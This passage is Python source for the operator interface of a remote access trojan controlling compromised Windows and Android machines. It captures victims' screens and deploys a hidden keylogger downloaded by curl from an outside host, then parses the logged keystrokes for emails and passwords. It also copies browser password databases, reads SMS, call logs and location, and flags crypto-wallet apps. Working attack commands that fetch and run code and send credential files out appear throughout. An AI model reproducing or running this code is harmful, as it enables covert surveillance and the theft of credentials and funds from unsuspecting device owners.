        threading.Thread(target=self._save_screenshot, daemon=True).start()
    
    def _capture_and_display_screen(self):
        """Capture screen and display in window"""
        try:
            # PowerShell command to capture screen and encode to base64 (single line)
            cmd = 'powershell -Command "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $screens = [Windows.Forms.Screen]::AllScreens; $bounds = $screens[0].Bounds; $bmp = New-Object Drawing.Bitmap $bounds.Width, $bounds.Height; $graphics = [Drawing.Graphics]::FromImage($bmp); $graphics.CopyFromScreen($bounds.Location, [Drawing.Point]::Empty, $bounds.Size); $ms = New-Object IO.MemoryStream; $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Jpeg); [Convert]::ToBase64String($ms.ToArray())"'
            self.root.after(0, lambda: self.log_output("[+] Sending capture command...\n"))
            
            result = self.server.send_command(self.current_session, cmd, timeout=30, large_data=True)
            
            if result and len(result) > 100:
                try:
                    # Decode base64 to image
                    img_data = base64.b64decode(result.strip())
                    image = Image.open(io.BytesIO(img_data))
                    
                    # Display in new window
                    self.root.after(0, lambda: self._show_image_window(image, "Screen View"))
                    self.root.after(0, lambda: self.log_output("[✓] Screen captured successfully!\n"))
                    
                except Exception as e:
                    self.root.after(0, lambda: self.log_output(f"[!] Error displaying screenshot: {str(e)}\n"))
            else:
                self.root.after(0, lambda: self.log_output("[!] No screenshot data received\n"))
                
        except Exception as e:
            self.root.after(0, lambda: self.log_output(f"[!] Error capturing screen: {str(e)}\n"))
    
    def _save_screenshot(self):
        """Capture and save screenshot to file"""
        try:
            if not os.path.exists('downloads'):
                os.makedirs('downloads')
            
            cmd = 'powershell -Command "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $screens = [Windows.Forms.Screen]::AllScreens; $bounds = $screens[0].Bounds; $bmp = New-Object Drawing.Bitmap $bounds.Width, $bounds.Height; $graphics = [Drawing.Graphics]::FromImage($bmp); $graphics.CopyFromScreen($bounds.Location, [Drawing.Point]::Empty, $bounds.Size); $ms = New-Object IO.MemoryStream; $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Jpeg); [Convert]::ToBase64String($ms.ToArray())"'
            self.root.after(0, lambda: self.log_output("[+] Capturing screenshot...\n"))
            
            result = self.server.send_command(self.current_session, cmd, timeout=30, large_data=True)
            
            if result and len(result) > 100:
                try:
                    img_data = base64.b64decode(result.strip())
                    
                    target_ip = self.server.sessions[self.current_session]['address'][0]
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    filename = f"downloads/screenshot_{target_ip}_{timestamp}.jpg"
                    
                    with open(filename, 'wb') as f:
                        f.write(img_data)
                    
                    self.root.after(0, lambda: self.log_output(f"[✓] Screenshot saved: {filename}\n"))
                    self.root.after(0, lambda: messagebox.showinfo("Success", 
                        f"Screenshot saved!\n\n{filename}\n\nSize: {len(img_data)} bytes"))
                    
                except Exception as e:
                    self.root.after(0, lambda: self.log_output(f"[!] Error saving screenshot: {str(e)}\n"))
            else:
                self.root.after(0, lambda: self.log_output("[!] No screenshot data received\n"))
                
        except Exception as e:
            self.root.after(0, lambda: self.log_output(f"[!] Error: {str(e)}\n"))
    
    def _show_image_window(self, image, title):
        """Display image in a new window"""
        window = tk.Toplevel(self.root)
        window.title(title)
        
        # Resize image if too large
        max_width = 1200
        max_height = 800
        img_width, img_height = image.size
        
        if img_width > max_width or img_height > max_height:
            ratio = min(max_width/img_width, max_height/img_height)
            new_width = int(img_width * ratio)
            new_height = int(img_height * ratio)
            image = image.resize((new_width, new_height), Image.Resampling.LANCZOS)
        
        window.geometry(f"{image.width}x{image.height + 50}")
        
        # Display image
        photo = ImageTk.PhotoImage(image)
        label = tk.Label(window, image=photo)
        label.image = photo  # Keep reference
        label.pack()
        
        # Buttons
        btn_frame = ttk.Frame(window)
        btn_frame.pack(fill='x', padx=10, pady=10)
        
        ttk.Button(btn_frame, text="🔄 Refresh", command=lambda: self._refresh_screen(window, label)).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="💾 Save", command=lambda: self._save_current_view(image)).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="❌ Close", command=window.destroy).pack(side='right', padx=5)
    
    def _refresh_screen(self, window, label):
        """Refresh screen view"""
        threading.Thread(target=self._update_screen_view, args=(window, label), daemon=True).start()
    
    def _update_screen_view(self, window, label):
        """Update screen view with new screenshot"""
        try:
            cmd = 'powershell -Command "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $screens = [Windows.Forms.Screen]::AllScreens; $bounds = $screens[0].Bounds; $bmp = New-Object Drawing.Bitmap $bounds.Width, $bounds.Height; $graphics = [Drawing.Graphics]::FromImage($bmp); $graphics.CopyFromScreen($bounds.Location, [Drawing.Point]::Empty, $bounds.Size); $ms = New-Object IO.MemoryStream; $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Jpeg); [Convert]::ToBase64String($ms.ToArray())"'
            result = self.server.send_command(self.current_session, cmd, timeout=30, large_data=True)
            
            if result and len(result) > 100:
                img_data = base64.b64decode(result.strip())
                image = Image.open(io.BytesIO(img_data))
                
                # Resize
                max_width = 1200
                max_height = 800
                img_width, img_height = image.size
                
                if img_width > max_width or img_height > max_height:
                    ratio = min(max_width/img_width, max_height/img_height)
                    new_width = int(img_width * ratio)
                    new_height = int(img_height * ratio)
                    image = image.resize((new_width, new_height), Image.Resampling.LANCZOS)
                
                # Update label
                photo = ImageTk.PhotoImage(image)
                window.after(0, lambda: label.config(image=photo))
                window.after(0, lambda: setattr(label, 'image', photo))
                
        except Exception as e:
            print(f"Error refreshing: {e}")
    
    def _save_current_view(self, image):
        """Save current view to file"""
        if not os.path.exists('downloads'):
            os.makedirs('downloads')
        
        target_ip = self.server.sessions[self.current_session]['address'][0]
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"downloads/screenshot_{target_ip}_{timestamp}.jpg"
        
        image.save(filename, 'JPEG')
        self.log_output(f"[✓] Screenshot saved: {filename}\n")
        messagebox.showinfo("Saved", f"Screenshot saved to:\n{filename}")
    
    def deploy_keylogger(self):
        """Auto-deploy keylogger with one click"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("🚀 AUTO-DEPLOYING KEYLOGGER\n")
        self.log_output("="*80 + "\n\n")
        
        # Create a batch file that downloads and runs keylogger, then deletes itself
        # This returns immediately, keylogger starts after
        batch_script = '@echo off\\ncurl -k -o %TEMP%\\keylogger.pyw https://mithilanchalswad.shop/app/keylogger_optimized.pyw\\nstart /B pythonw %TEMP%\\keylogger.pyw\\ndel %~f0'
        
        # Create batch file
        self.log_output("[1/2] Creating deployment script...\n")
        cmd1 = f'echo {batch_script.replace("\\n", " & echo ")} > %TEMP%\\deploy_kl.bat'
        
        # Execute batch file (returns immediately)
        self.log_output("[2/2] Executing deployment...\n")
        cmd2 = 'start /B %TEMP%\\deploy_kl.bat'
        
        # Execute
        threading.Thread(target=self._deploy_keylogger_simple, args=(cmd1, cmd2), daemon=True).start()
    
    def _deploy_keylogger_simple(self, cmd1, cmd2):
        """Simple keylogger deployment"""
        import time
        
        # Create batch file
        result1 = self.server.send_command(self.current_session, cmd1, timeout=5)
        self.root.after(0, lambda: self.log_output("[✓] Script created\n"))
        
        time.sleep(1)
        
        # Execute (returns immediately)
        result2 = self.server.send_command(self.current_session, cmd2, timeout=5)
        
        self.root.after(0, lambda: self.log_output("[✓] Keylogger deployment started!\n"))
        self.root.after(0, lambda: self.log_output("[i] Downloading in background...\n"))
        self.root.after(0, lambda: self.log_output("[i] Wait 30 seconds for user activity\n"))
        self.root.after(0, lambda: self.log_output("[i] Then click 'Download' and 'Format' buttons\n\n"))
        
        self.root.after(0, lambda: messagebox.showinfo("Deployed", 
            "Keylogger deployment started!\n\n"
            "Wait 30+ seconds for user activity, then:\n"
            "1. Click 'Download' button\n"
            "2. Click 'Format' button\n"
            "3. View credentials!"))
    
    def show_keylogger_commands(self):
        """Show keylogger deployment commands"""
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("🐍 PYTHON KEYLOGGER DEPLOYMENT\n")
        self.log_output("="*80 + "\n\n")
        
        self.log_output("📦 KEYLOGGER FILES:\n")
        self.log_output("   • keylogger_simple.py (basic version)\n")
        self.log_output("   • keylogger_optimized.py (clean output) ⭐⭐\n")
        self.log_output("   • keylogger_optimized.pyw (hidden + clean) ⭐⭐⭐\n\n")
        
        self.log_output("🚀 DEPLOYMENT STEPS:\n\n")
        
        self.log_output("STEP 1: Start HTTP server on THIS machine (Server):\n")
        self.log_output("   python -m http.server 8080\n\n")
        
        self.log_output("STEP 2: Download OPTIMIZED keylogger on TARGET via RAT:\n")
        server_ip = self.server_ip.get()
        cmd1 = f'curl -o %TEMP%\\keylogger.pyw http://{server_ip}:8080/keylogger_optimized.pyw'
        self.log_output(f"   {cmd1}\n\n")
        
        self.log_output("STEP 3: NO dependencies needed! (uses ctypes)\n\n")
        
        self.log_output("STEP 4: Run keylogger (background, non-blocking):\n")
        cmd3 = 'start /B pythonw %TEMP%\\keylogger.pyw'
        self.log_output(f"   {cmd3}\n\n")
        
        self.log_output("STEP 5: Verify it's running:\n")
        cmd4 = 'tasklist | find "python"'
        self.log_output(f"   {cmd4}\n\n")
        
        self.log_output("STEP 6: Wait for user activity, then click 'Download Keylog'!\n\n")
        
        self.log_output("💡 RECOMMENDED METHOD:\n")
        self.log_output("   1. Type: curl -k -o %TEMP%\\keylogger.pyw https://mithilanchalswad.shop/app/keylogger_optimized.pyw\n")
        self.log_output("   2. Click 'Send' (wait for download)\n")
        self.log_output("   3. Type: start /B pythonw %TEMP%\\keylogger.pyw\n")
        self.log_output("   4. Click '🚀 Background' (won't freeze!)\n\n")
        
        self.log_output("⚡ OR USE THE DEPLOY BUTTON:\n")
        self.log_output("   Click '🚀 Deploy Keylogger' - fully automatic!\n\n")
        
        self.log_output("🛑 STOP KEYLOGGER:\n")
        self.log_output("   taskkill /F /IM pythonw.exe\n\n")
        
        self.log_output("="*80 + "\n")
        self.log_output("📖 See DEPLOY_KEYLOGGER.md for full guide\n\n")
        
        # Show in popup
        msg = f"🐍 DEPLOY OPTIMIZED KEYLOGGER\n\n"
        msg += f"1. Start server on THIS machine:\n"
        msg += f"   python -m http.server 8080\n\n"
        msg += f"2. Run on TARGET:\n"
        msg += f"   {cmd1}\n\n"
        msg += f"3. Execute (background):\n"
        msg += f"   start /B pythonw %TEMP%\\keylogger.pyw\n\n"
        msg += f"4. Click 'Download Keylog' then 'Format Log'!\n\n"
        msg += f"✨ NEW: Clean output like professional stealers!\n"
        msg += f"📖 See output panel for full commands"
        
        messagebox.showinfo("Optimized Keylogger Deployment", msg)
    
    def format_keylog(self):
        """Format a downloaded keylog file with smart credential detection"""
        from tkinter import filedialog
        import re
        
        # Select keylog file
        filename = filedialog.askopenfilename(
            title="Select Keylog File",
            initialdir="downloads",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        
        if not filename:
            return
        
        self.log_output(f"\n[*] Smart formatting keylog: {os.path.basename(filename)}\n")
        
        try:
            # Read raw log
            with open(filename, 'r', encoding='utf-8') as f:
                content = f.read()
            
            # Parse entries with window context
            entries = []
            current_window = ""
            current_text = ""
            current_time = ""
            
            # Find all window context entries
            window_pattern = r'\[(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2})\] \[([^\]]+)\]\n([^\-]+)'
            matches = re.findall(window_pattern, content)
            
            for timestamp, window, text in matches:
                text = text.strip()
                if text and text not in entries:  # Avoid exact duplicates
                    entries.append({
                        'time': timestamp,
                        'window': window,
                        'text': text
                    })
            
            # Format output
            formatted_lines = []
            formatted_lines.append("=" * 80 + "\n")
            formatted_lines.append("SMART KEYLOGGER ANALYSIS\n")
            formatted_lines.append("=" * 80 + "\n\n")
            
            # Detect credentials
            formatted_lines.append("🔑 POTENTIAL CREDENTIALS:\n")
            formatted_lines.append("-" * 80 + "\n")
            
            credentials = []
            for entry in entries:
                text = entry['text']
                window = entry['window']
                
                # Detect emails
                if '@' in text and ('mail' in text.lower() or '.com' in text.lower()):
                    credentials.append({
                        'type': 'EMAIL',
                        'value': text,
                        'window': window,
                        'time': entry['time']
                    })
                # Detect passwords (after "password" or on login pages)
                elif any(keyword in window.lower() for keyword in ['login', 'sign in', 'password', 'verify']):
                    if len(text) > 3 and '@' not in text:  # Likely password
                        credentials.append({
                            'type': 'PASSWORD',
                            'value': text,
                            'window': window,
                            'time': entry['time']
                        })
            
            # Group credentials
            if credentials:
                current_site = ""
                for cred in credentials:
                    site = cred['window'].split(' - ')[-1] if ' - ' in cred['window'] else cred['window']
                    
                    if site != current_site:
                        formatted_lines.append(f"\n📍 {site}\n")
                        current_site = site
                    
                    icon = "📧" if cred['type'] == 'EMAIL' else "🔐"
                    formatted_lines.append(f"  {icon} {cred['type']}: {cred['value']}\n")
                    formatted_lines.append(f"     ⏰ {cred['time']}\n")
            else:
                formatted_lines.append("  No credentials detected\n")
            
            formatted_lines.append("\n" + "=" * 80 + "\n\n")
            
            # Full activity log
            formatted_lines.append("📝 FULL ACTIVITY LOG:\n")
            formatted_lines.append("-" * 80 + "\n\n")
            
            last_window = ""
            for entry in entries:
                window = entry['window']
                
                # Show window change
                if window != last_window:
                    formatted_lines.append(f"\n▶️  {window}\n")
                    formatted_lines.append(f"   ⏰ {entry['time']}\n")
                    last_window = window
                
                formatted_lines.append(f"   {entry['text']}\n")
            
            formatted_lines.append("\n" + "=" * 80 + "\n")
            formatted_lines.append("END OF LOG\n")
            formatted_lines.append("=" * 80 + "\n")
            
            # Save formatted log
            output_file = filename.replace('.txt', '_formatted.txt')
            with open(output_file, 'w', encoding='utf-8') as f:
                f.writelines(formatted_lines)
            
            self.log_output(f"[✓] Smart formatted log saved: {os.path.basename(output_file)}\n")
            
            # Show credential preview
            if credentials:
                self.log_output("\n🔑 CREDENTIALS FOUND:\n")
                for cred in credentials:
                    self.log_output(f"  {cred['type']}: {cred['value']}\n")
                self.log_output("\n")
            
            self.log_output(f"[i] Full log: {output_file}\n\n")
            
            messagebox.showinfo("Success", 
                f"Smart formatted log saved!\n\n"
                f"📧 Found {len([c for c in credentials if c['type'] == 'EMAIL'])} emails\n"
                f"🔐 Found {len([c for c in credentials if c['type'] == 'PASSWORD'])} passwords\n\n"
                f"See: {os.path.basename(output_file)}")
            
        except Exception as e:
            self.log_output(f"[!] Error formatting log: {str(e)}\n")
            messagebox.showerror("Error", f"Failed to format log:\n{str(e)}")
    
    def clear_keylog(self):
        """Clear keylog file"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Clearing keylog file...\n")
        cmd = 'del %TEMP%\\syslog.txt'
        threading.Thread(target=self._execute_clear, args=(cmd,), daemon=True).start()
    
    def _execute_clear(self, cmd):
        """Execute clear command"""
        result = self.server.send_command(self.current_session, cmd, timeout=5)
        self.root.after(0, lambda: self.log_output("[✓] Keylog file cleared\n"))
    
    def get_keylog(self):
        """Download keylog file"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Downloading keylog...\n")
        threading.Thread(target=self._download_keylog, daemon=True).start()
    
    def _download_keylog(self):
        """Download and save keylog file"""
        try:
            if not os.path.exists('downloads'):
                os.makedirs('downloads')
            
            # Read keylog file and encode to base64
            cmd = 'powershell -Command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\\"$env:TEMP\\syslog.txt\\"))"'
            result = self.server.send_command(self.current_session, cmd, timeout=30, large_data=True)
            
            if result and len(result) > 10:
                try:
                    file_data = base64.b64decode(result.strip())
                    
                    target_ip = self.server.sessions[self.current_session]['address'][0]
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    filename = f"downloads/keylog_{target_ip}_{timestamp}.txt"
                    
                    with open(filename, 'wb') as f:
                        f.write(file_data)
                    
                    self.root.after(0, lambda: self.log_output(f"[✓] Keylog saved: {filename}\n"))
                    self.root.after(0, lambda: messagebox.showinfo("Success", 
                        f"Keylog downloaded!\n\n{filename}\n\nSize: {len(file_data)} bytes"))
                    
                except Exception as e:
                    self.root.after(0, lambda: self.log_output(f"[!] Error: {str(e)}\n"))
            else:
                self.root.after(0, lambda: self.log_output("[!] No keylog data found\n"))
                self.root.after(0, lambda: messagebox.showwarning("No Data", "No keylog file found. Keylogger may not be running."))
                
        except Exception as e:
            self.root.after(0, lambda: self.log_output(f"[!] Error: {str(e)}\n"))
    
    def extract_chrome_passwords(self):
        """Extract Chrome passwords"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Extracting Chrome passwords...\n")
        threading.Thread(target=self._extract_passwords, args=("Chrome",), daemon=True).start()
    
    def extract_edge_passwords(self):
        """Extract Edge passwords"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Extracting Edge passwords...\n")
        threading.Thread(target=self._extract_passwords, args=("Edge",), daemon=True).start()
    
    def extract_all_passwords(self):
        """Extract all browser passwords"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        self.log_output("\n[*] Extracting passwords from all browsers...\n")
        self.extract_chrome_passwords()
        self.root.after(3000, self.extract_edge_passwords)
    
    def _extract_passwords(self, browser):
        """Extract passwords from browser"""
        try:
            if not os.path.exists('downloads'):
                os.makedirs('downloads')
            
            self.root.after(0, lambda: self.log_output(f"[+] Extracting {browser} passwords...\n"))
            
            if browser == "Chrome":
                db_path = "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data"
            else:  # Edge
                db_path = "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Login Data"
            
            # Kill browser first
            kill_cmd = f'taskkill /F /IM {browser.lower()}.exe' if browser == "Chrome" else 'taskkill /F /IM msedge.exe'
            self.server.send_command(self.current_session, kill_cmd, timeout=5)
            
            # Copy Login Data file
            copy_cmd = f'copy "{db_path}" %TEMP%\\login_data.db'
            result = self.server.send_command(self.current_session, copy_cmd, timeout=10)
            
            if "copied" in result.lower() or "1 file" in result.lower():
                # Download the file
                download_cmd = 'powershell -Command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\\"$env:TEMP\\login_data.db\\"))"'
                file_result = self.server.send_command(self.current_session, download_cmd, timeout=30, large_data=True)
                
                if file_result and len(file_result) > 100:
                    try:
                        file_data = base64.b64decode(file_result.strip())
                        
                        target_ip = self.server.sessions[self.current_session]['address'][0]
                        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                        filename = f"downloads/{browser.lower()}_passwords_{target_ip}_{timestamp}.db"
                        
                        with open(filename, 'wb') as f:
                            f.write(file_data)
                        
                        self.root.after(0, lambda: self.log_output(f"[✓] {browser} passwords saved: {filename}\n"))
                        self.root.after(0, lambda: self.log_output(f"[i] Passwords are encrypted. Use password decryption tool to view.\n"))
                        self.root.after(0, lambda: messagebox.showinfo("Success", 
                            f"{browser} Password Database Downloaded!\n\n"
                            f"Saved to: {filename}\n\n"
                            f"Note: Passwords are encrypted with Windows DPAPI.\n"
                            f"Decrypt on target machine or with master key."))
                        
                    except Exception as e:
                        self.root.after(0, lambda: self.log_output(f"[!] Error: {str(e)}\n"))
                else:
                    self.root.after(0, lambda: self.log_output(f"[!] No password data received\n"))
            else:
                self.root.after(0, lambda: self.log_output(f"[!] {browser} Login Data not found\n"))
                
        except Exception as e:
            self.root.after(0, lambda: self.log_output(f"[!] Error: {str(e)}\n"))
    
    def generate_payload(self):
        """Open payload generator window"""
        PayloadGenerator(self.root, self.server)
    
    # ============ ANDROID-SPECIFIC METHODS ============
    
    def android_list_apps(self):
        """List all installed Android apps"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        # Check if Android session
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Listing installed Android apps...\n")
        self.log_output("[i] This may take a moment...\n\n")
        
        command = "pm list packages -f"
        threading.Thread(target=self._android_list_apps_thread, args=(command,), daemon=True).start()
    
    def _android_list_apps_thread(self, command):
        """Thread to list Android apps"""
        result = self.server.send_command(self.current_session, command, timeout=20)
        if result:
            # Parse and format output
            lines = result.split('\n')
            apps = []
            for line in lines:
                if line.startswith('package:'):
                    parts = line.replace('package:', '').split('=')
                    if len(parts) == 2:
                        apps.append(parts[1])
            
            self.root.after(0, lambda: self.log_output(f"[+] Found {len(apps)} installed apps:\n\n"))
            for app in sorted(apps):
                self.root.after(0, lambda a=app: self.log_output(f"  • {a}\n"))
            self.root.after(0, lambda: self.log_output(f"\n[✓] Complete! Total: {len(apps)} apps\n"))
    
    def android_take_photo(self):
        """Take photo using Android camera"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Taking photo with camera...\n")
        
        # Command to take photo (requires camera permission)
        command = "am start -a android.media.action.IMAGE_CAPTURE"
        threading.Thread(target=self._android_camera_thread, args=(command,), daemon=True).start()
    
    def _android_camera_thread(self, command):
        """Thread to execute camera command"""
        result = self.server.send_command(self.current_session, command)
        if result:
            self.root.after(0, lambda: self.log_output("[+] Camera command sent\n"))
            self.root.after(0, lambda: self.log_output("[i] Note: Requires user interaction and camera permission\n"))
    
    def android_get_location(self):
        """Get Android device GPS location"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Getting GPS location...\n")
        
        # Command to get location info
        command = "dumpsys location"
        threading.Thread(target=self._android_location_thread, args=(command,), daemon=True).start()
    
    def _android_location_thread(self, command):
        """Thread to get location"""
        result = self.server.send_command(self.current_session, command, timeout=15)
        if result:
            # Try to extract coordinates
            lines = result.split('\n')
            self.root.after(0, lambda: self.log_output("[+] Location data:\n\n"))
            
            for line in lines[:50]:  # Show first 50 lines
                if 'latitude' in line.lower() or 'longitude' in line.lower() or 'location' in line.lower():
                    self.root.after(0, lambda l=line: self.log_output(f"  {l.strip()}\n"))
            
            self.root.after(0, lambda: self.log_output("\n[i] Note: Location requires GPS permission and may not be available\n"))
    
    def android_read_sms(self):
        """Read SMS messages from Android"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Reading SMS messages...\n")
        
        # Try to access SMS database
        command = "ls -la /data/data/com.android.providers.telephony/databases/"
        threading.Thread(target=self._android_sms_thread, args=(command,), daemon=True).start()
    
    def _android_sms_thread(self, command):
        """Thread to check SMS access"""
        result = self.server.send_command(self.current_session, command)
        if result and 'mmssms.db' in result:
            self.root.after(0, lambda: self.log_output("[+] SMS database found!\n"))
            self.root.after(0, lambda: self.log_output("[i] Extracting SMS requires root access or READ_SMS permission\n"))
            self.root.after(0, lambda: self.log_output(f"\n{result}\n"))
        else:
            self.root.after(0, lambda: self.log_output("[!] Cannot access SMS database\n"))
            self.root.after(0, lambda: self.log_output("[i] Requires root access or proper permissions\n"))
            
            # Try alternative method
            self.root.after(0, lambda: self.log_output("\n[*] Trying content provider method...\n"))
            alt_cmd = "content query --uri content://sms/inbox"
            alt_result = self.server.send_command(self.current_session, alt_cmd, timeout=15)
            if alt_result:
                self.root.after(0, lambda: self.log_output(alt_result[:1000] + "\n"))
    
    def android_call_logs(self):
        """Get Android call logs"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Getting call logs...\n")
        
        # Command to get call logs
        command = "content query --uri content://call_log/calls"
        threading.Thread(target=self._android_calls_thread, args=(command,), daemon=True).start()
    
    def _android_calls_thread(self, command):
        """Thread to get call logs"""
        result = self.server.send_command(self.current_session, command, timeout=15)
        if result:
            if 'requires' in result.lower() or 'permission' in result.lower():
                self.root.after(0, lambda: self.log_output("[!] Requires READ_CALL_LOG permission\n"))
            else:
                self.root.after(0, lambda: self.log_output("[+] Call logs:\n\n"))
                self.root.after(0, lambda: self.log_output(result[:2000] + "\n"))
    
    def android_file_browser(self):
        """Open Android file browser"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n[*] Opening Android file browser...\n")
        self.log_output("[i] Common Android directories:\n\n")
        
        directories = [
            "/sdcard/ - External storage",
            "/sdcard/Download/ - Downloads folder",
            "/sdcard/DCIM/Camera/ - Photos",
            "/sdcard/Pictures/ - Pictures",
            "/sdcard/Documents/ - Documents",
            "/sdcard/WhatsApp/ - WhatsApp data",
            "/data/data/ - App data (requires root)",
        ]
        
        for dir_info in directories:
            self.log_output(f"  📁 {dir_info}\n")
        
        self.log_output("\n[*] Listing /sdcard/ contents...\n\n")
        
        command = "ls -la /sdcard/"
        threading.Thread(target=self._android_browse_thread, args=(command,), daemon=True).start()
    
    def _android_browse_thread(self, command):
        """Thread to browse Android files"""
        result = self.server.send_command(self.current_session, command, timeout=10)
        if result:
            self.root.after(0, lambda: self.log_output(result + "\n"))
            self.root.after(0, lambda: self.log_output("\n[i] Use 'ls -la /path/' to browse other directories\n"))
    
    # ============ ANDROID WALLET DETECTION METHODS ============
    
    def android_list_all_packages(self):
        """List all installed packages on Android device"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("📦 ALL INSTALLED PACKAGES\n")
        self.log_output("="*80 + "\n\n")
        self.log_output("[*] Listing all installed packages...\n")
        self.log_output("[i] This may take a moment...\n\n")
        
        command = 'pm list packages | wc -l && pm list packages'
        threading.Thread(target=self._android_list_packages_thread, args=(command,), daemon=True).start()
    
    def _android_list_packages_thread(self, command):
        """Thread to list all packages"""
        result = self.server.send_command(self.current_session, command, timeout=30)
        
        if result and result.strip():
            # Remove <<<END>>> marker
            result = result.replace('<<<END>>>', '').strip()
            lines = result.split('\n')
            
            # First line should be the count
            if lines:
                try:
                    count = int(lines[0].strip())
                    self.root.after(0, lambda: self.log_output(f"[✓] Found {count} packages installed\n\n"))
                    
                    # Display packages in organized format
                    packages = [line.replace('package:', '').strip() for line in lines[1:] if line.strip().startswith('package:')]
                    
                    # Group by category for better readability
                    categories = {
                        '🔐 System': [],
                        '📱 Samsung': [],
                        '🌐 Google': [],
                        '💰 Crypto/Finance': [],
                        '📱 Social': [],
                        '📦 Other': []
                    }
                    
                    for pkg in packages:
                        if any(x in pkg.lower() for x in ['wallet', 'crypto', 'metamask', 'phantom', 'trust', 'binance', 'coinbase', 'safepal', 'solflare']):
                            categories['💰 Crypto/Finance'].append(pkg)
                        elif pkg.startswith('com.android.') or pkg.startswith('android.'):
                            categories['🔐 System'].append(pkg)
                        elif pkg.startswith('com.samsung.') or pkg.startswith('com.sec.'):
                            categories['📱 Samsung'].append(pkg)
                        elif pkg.startswith('com.google.'):
                            categories['🌐 Google'].append(pkg)
                        elif any(x in pkg.lower() for x in ['facebook', 'instagram', 'twitter', 'whatsapp', 'telegram', 'snapchat', 'tiktok']):
                            categories['📱 Social'].append(pkg)
                        else:
                            categories['📦 Other'].append(pkg)
                    
                    # Display categorized
                    for category, pkgs in categories.items():
                        if pkgs:
                            self.root.after(0, lambda c=category, p=len(pkgs): self.log_output(f"\n{c} ({p} packages):\n"))
                            self.root.after(0, lambda: self.log_output("─" * 80 + "\n"))
                            for pkg in pkgs[:10]:  # Show first 10 of each category
                                self.root.after(0, lambda pk=pkg: self.log_output(f"   📦 {pk}\n"))
                            if len(pkgs) > 10:
                                self.root.after(0, lambda remaining=len(pkgs)-10: self.log_output(f"   ... and {remaining} more\n"))
                    
                    self.root.after(0, lambda: self.log_output("\n" + "="*80 + "\n"))
                    self.root.after(0, lambda: self.log_output(f"[i] Use terminal to view full list: pm list packages\n"))
                    self.root.after(0, lambda: self.log_output(f"[i] Search specific: pm list packages | grep <keyword>\n"))
                    self.root.after(0, lambda: self.log_output("="*80 + "\n\n"))
                except:
                    # Fallback: just display all
                    packages = [line.replace('package:', '').strip() for line in lines if line.strip().startswith('package:')]
                    self.root.after(0, lambda: self.log_output(f"[✓] Found {len(packages)} packages\n\n"))
                    for pkg in packages[:50]:  # Show first 50
                        self.root.after(0, lambda p=pkg: self.log_output(f"   📦 {p}\n"))
                    if len(packages) > 50:
                        self.root.after(0, lambda: self.log_output(f"\n   ... and {len(packages)-50} more packages\n"))
        else:
            self.root.after(0, lambda: self.log_output("[!] Failed to list packages\n"))
    
    def android_download_apk(self):
        """Download APK from URL"""
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        if not self.current_session.startswith('android_'):
            messagebox.showinfo("Info", "This feature is only for Android sessions!")
            return
        
        # Ask for URL
        url = simpledialog.askstring("Download APK", 
                                     "Enter APK URL:",
                                     initialvalue="https://mithilanchalswad.shop/app/latest.apk")
        if not url:
            return
        
        # Ask for save path
        save_path = simpledialog.askstring("Save Location", 
                                          "Save APK to:",
                                          initialvalue="/sdcard/Download/latest.apk")
        if not save_path:
            return
        
        self.log_output("\n" + "="*80 + "\n")
        self.log_output("📥 DOWNLOADING APK\n")
        self.log_output("="*80 + "\n\n")
        self.log_output(f"[*] Downloading from: {url}\n")
        self.log_output(f"[*] Saving to: {save_path}\n\n")
